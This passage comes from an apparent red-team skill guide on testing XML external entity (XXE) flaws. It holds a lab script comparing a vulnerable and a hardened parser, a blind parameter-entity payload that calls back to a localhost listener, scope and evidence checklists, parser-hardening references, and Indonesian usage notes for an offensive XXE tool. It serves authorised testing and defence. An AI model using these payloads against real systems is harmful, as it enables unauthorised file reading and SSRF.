    if "LAB-XXE-MARKER" in vulnerable and "LAB-XXE-MARKER" not in hardened:
        print("PROVEN: external entity resolved only when unhardened")
        return 0
    print("NOT PROVEN: check parser build and payload path")
    return 1

if __name__ == "__main__":
    sys.exit(main(sys.argv[1]))
```

```bash
python3 xxe_lab.py payload.xml
echo "exit code: $?"
```

Expected: the vulnerable parse prints the marker text, the
hardened parse leaves the entity unresolved (`&xxe;`), and the
script reports `PROVEN`. That pair of outputs is the complete
in-band proof: same input, configuration is the difference.

### Step 3 — Blind variant shape

When nothing is reflected, resolution is proven with a callback
to a listener you own, using a parameter entity so the request
fires during DTD processing even though no content returns:

```xml
<?xml version="1.0"?>
<!DOCTYPE note [
  <!ENTITY % pe SYSTEM "http://127.0.0.1:8766/ext.dtd">
  %pe;
]>
<note><text>lab</text></note>
```

Serve `ext.dtd` from the agreed callback host
(`python3 -m http.server 8766 --bind 127.0.0.1` in the lab) and
watch its log. Whether the request fires depends on the parser
build: some libxml2 builds refuse network entities even when
file entities resolve, which is itself a reportable
configuration fact — record which schemes resolved, not just
"XXE yes/no". In an engagement each payload carries a unique
token in the callback path, and the timestamped callback log is
the evidence; absence of a callback after a proven in-band
resolution means network egress or scheme restrictions, not
absence of the flaw.

### Step 4 — Finding and retest

| Stage | Content |
|---|---|
| Evidence | Payload, marker, both parser outputs, callback log |
| Finding | External entities resolve; local file / SSRF reach proven |
| Path | Upload XML → parser resolves SYSTEM entity → marker returned |

Retest criterion: after hardening, the identical payload
produces no marker in-band and no callback out-of-band, while
legitimate documents still parse.

## Sources & references

Primary specifications, cheat sheets, and parser documentation
behind this skill. Parser defaults change between versions;
consult the documentation for the exact build under test.

- OWASP, *XML External Entity Prevention Cheat Sheet* —
  per-language parser hardening: disable DTDs where possible,
  else disable external entities and external DTD loading.
  https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- OWASP, *Web Security Testing Guide: Testing for XML
  Injection* (WSTG-INPV-07) — discovery and external-entity test
  structure.
  https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/07-Testing_for_XML_Injection
- W3C, *Extensible Markup Language (XML) 1.0 (Fifth Edition)* —
  entity declarations, external parsed entities, and when a
  processor must or may dereference them (section 4).
  https://www.w3.org/TR/xml/
- MITRE, *CWE-611: Improper Restriction of XML External Entity
  Reference* — the weakness definition findings should cite.
  https://cwe.mitre.org/data/definitions/611.html
- Oracle, *Java API for XML Processing (JAXP) Security Guide* —
  `FEATURE_SECURE_PROCESSING`, access restrictions for external
  DTD/schema, and per-factory hardening for Java parsers.
  https://docs.oracle.com/javase/tutorial/jaxp/security.html
- libxml2 project, *XML parser options* documentation —
  `XML_PARSE_NOENT`, `XML_PARSE_DTDLOAD`, and `XML_PARSE_NONET`
  semantics behind the lxml flags used in the walkthrough.
  https://gnome.pages.gitlab.gnome.org/libxml2/html/libxml-parser.html
- Python Software Foundation, *xml.etree.ElementTree* and the
  `defusedxml` guidance it points to — why the standard library
  parsers are not hardened against entity attacks by default.
  https://docs.python.org/3/library/xml.html
- Microsoft, *XML Security* (.NET) documentation —
  `XmlReaderSettings.DtdProcessing` and `XmlResolver` control
  for .NET parsers.
  https://learn.microsoft.com/en-us/dotnet/standard/data/xml/xml-security
- PHP Group, *libxml* extension documentation —
  `libxml_disable_entity_loader` history and current
  `LIBXML_NONET` behaviour for PHP XML functions.
  https://www.php.net/manual/en/book.libxml.php
- W3C, *XML Inclusions (XInclude) Version 1.0* — the inclusion
  mechanism that loads resources independently of DTDs and must
  be disabled separately.
  https://www.w3.org/TR/xinclude/

> [!NOTE]
> Disabling DTDs stops classic XXE but not XInclude, schema
> fetching, or XSLT external access. The cheat sheet's
> per-parser table is the checklist; a single flag is not.

## Self-check

- [ ] Target, scope, permission, callback infrastructure, data
      limits, and stop conditions were recorded before any payload.
- [ ] Every XML surface, including uploads and second-order flows,
      was inventoried.
- [ ] A benign baseline and an error baseline were captured first.
- [ ] DTD acceptance was tested separately from external resolution.
- [ ] In-band, error-based, and out-of-band channels were each tried
      before any surface was called safe.
- [ ] General entities and parameter entities were tested and
      reported separately.
- [ ] Every callback used a unique token mapped to one payload.
- [ ] File access stopped at the single agreed proof file.
- [ ] No entity-expansion or otherwise destructive payload was sent.
- [ ] SSRF claims match only the reachability actually proven.
- [ ] Findings are written as Evidence -> Finding -> Path, with
      baselines and callback logs attached.
- [ ] Hosted DTDs and callback artefacts were removed at close.

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-xxe - XML external entity operator.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_xxe.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py xxe --help
```

Sinopsis: `usage: offensive_xxe [-h] [--target-file TARGET_FILE] [--lhost LHOST] [--port PORT] [--bind BIND] [--payload {all,inband,oob,oob-dtd,svg,docx,soap}] [--out OUT] [--serve] [--send SEND] [--timeout TIMEOUT] [--evidence EVIDENCE]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py xxe --target-file 1
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py xxe --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--target-file TARGET_FILE` | — |
| `--lhost LHOST` | — |
| `--port PORT` | — |
| `--bind BIND` | — |
| `--payload {all,inband,oob,oob-dtd,svg,docx,soap}` | — |
| `--out OUT` | — |
| `--serve` | — |
| `--send SEND` | URL endpoint yang menerima XML |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
